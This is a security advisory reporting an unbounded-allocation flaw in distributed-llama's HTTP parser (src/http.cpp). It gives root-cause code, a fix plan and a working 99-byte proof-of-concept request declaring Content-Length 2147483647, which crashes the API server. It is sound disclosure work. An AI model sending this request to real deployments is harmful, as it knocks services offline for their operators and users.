# distributed-llama — unauthenticated HTTP `Content-Length` causes unbounded allocation and terminates `dllama-api` / `systemone-api` (CWE-770)

**Date:** 2026-12-31
**Target:** b4rtaz/distributed-llama, `src/http.cpp` (`readHttpRequest`, `handleHttpRequest`), current `main` at commit `a92737f02c45323155f7eb49cb638b3f8dab4b3e` (2026-12-25)
**Reporter:** Xinyu.Su — Information Engineering University, Zhengzhou, China (xinyu.su@zut.edu.cn)
**Status:** Reported upstream as issue #312 (2026-12-31). No upstream fix as of 2026-12-31. No CVE/GHSA assigned.

---

## 1. Summary

`readHttpRequest()` parses the HTTP `Content-Length` header with `std::stoi()` and
passes the result directly to `std::vector<char>(contentLength)` without any
upper bound. A single 99-byte unauthenticated HTTP POST declaring
`Content-Length: 2147483647` triggers a ~2 GiB allocation; the resulting
`std::bad_alloc` is not caught by `handleHttpRequest()` and terminates the entire
`dllama-api` / `systemone-api` process.

## 2. Affected component

| Item | Value |
|---|---|
| Product | b4rtaz/distributed-llama |
| Component | `src/http.cpp`, `readHttpRequest()` (`:65-95`, allocation at `:91`), `handleHttpRequest()` (`:225-240`) |
| Entry point | `HttpServer::run()` → `readHttpRequest()` before route dispatch; used by `src/dllama-api.cpp` and `src/systemone-api.cpp` |
| Version | current `main` (commit `a92737f02c45`, 2026-12-25); also present in earlier commits |
| Authentication | none on the HTTP listener |
| Impact | remote denial of service (API process termination / memory exhaustion) |
| CWE | CWE-770 (Allocation of Resources Without Limits or Throttling); CWE-248 (Uncaught Exception) |
| CVSS v3.1 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H = 7.5` (High) |

## 3. Root cause

```cpp
// src/http.cpp:65-95  readHttpRequest()
int contentLength = 0;
...
if (key == "Content-Length") {
    contentLength = std::stoi(value);   // no upper bound; may be up to INT_MAX
    ...
}
...
if (contentLength > 0) {
    if (extraReadPastHeader.size() > static_cast<size_t>(contentLength))
        throw HttpRequestException("Received more body data than Content-Length header said");
    contentLength -= extraReadPastHeader.size();

    std::vector<char> body(contentLength);  // :91 -> up to 2 GiB allocation
    socket.read(body.data(), body.size());
    ...
}
```

`handleHttpRequest()` (`src/http.cpp:225-240`) catches only
`NnTransferSocketException`, `HttpRequestException` and `NnExecutorException`
(lines 232, 234, 236). `std::bad_alloc` escapes the detached pthread's start
routine and invokes `std::terminate()`.

The same function also accumulates `headerData.append(buffer)` (line 44) in an
unbounded loop until `\r\n\r\n` or `\n\n` is seen; oversized headers are a
second unbounded-allocation path in the same parser.

## 4. Proof of concept

`pocs/poc_http_content_length_oom.py` sends exactly 99 bytes:

```http
POST /v1/chat/completions HTTP/1.1
Host: localhost
Content-Length: 2147483647

{}
```

Build and run (Linux):

```sh
make -j8 dllama-api
(ulimit -v 262144; ./dllama-api --port 9990 --nthreads 4 --max-seq-len 1024 \
    --temperature 0 --buffer-float-type q80 \
    --model <model.m> --tokenizer <tokenizer.t>) &
python3 pocs/poc_http_content_length_oom.py 127.0.0.1 9990
```

Verified on `main` at `a92737f02c45` (Linux x86-64, GCC 13.3); the server runs
under a 256 MiB virtual-memory cap to model the Raspberry Pi / home-device
deployments this project targets. Result (`evidence/http_content_length_oom.log`,
also reproduced with an unmodified `src/http.cpp` + `src/nn/nn-socket.cpp`
harness):

```text
terminate called after throwing an instance of 'std::bad_alloc'
  what():  std::bad_alloc
```

The server exits immediately after the single request. Without a memory cap the
process either allocates ~2 GiB per request (across concurrent request threads)
or blocks in `socket.read()` waiting for 2 GiB of body bytes; both outcomes deny
service to legitimate clients.

## 5. Impact

Any host that can reach the API port can terminate `dllama-api` or
`systemone-api` with a single unauthenticated ~100-byte request, repeatedly. No
model file, credentials, or user interaction is required. Because each HTTP
connection is handled in a separate detached thread, concurrent requests amplify
memory consumption linearly.

## 6. Fix

1. Cap `Content-Length` at a configurable maximum (e.g. 1-16 MiB depending on
   max context) and reject larger values with `HTTP/1.1 413 Payload Too Large`.
2. Reject negative or non-numeric `Content-Length` values and use `std::stoll`
   with full-string consumption checks.
3. Cap accumulated header bytes (e.g. 64 KiB) before `headerData.append()`.
4. Catch `std::bad_alloc` and `std::exception` in `handleHttpRequest()` so a
   single malformed request returns `400`/`413` instead of terminating the
   process.

## 7. Dedup / disclosure notes

* No `SECURITY.md` and no GitHub Security Advisories exist for this repository;
  the maintainer previously handled security report #308 as a public issue and
  fixed it in a public commit.
* Open PR #311 ("fix: dllama-api: handle invalid requests and lowercase
  headers", 2026-12-30) addresses header case sensitivity, missing JSON fields
  and uncaught `std::exception`, but its diff does **not** bound
  `contentLength` or `headerData`. This is a separate, unpatched defect.
* Upstream issue: https://github.com/b4rtaz/distributed-llama/issues/312
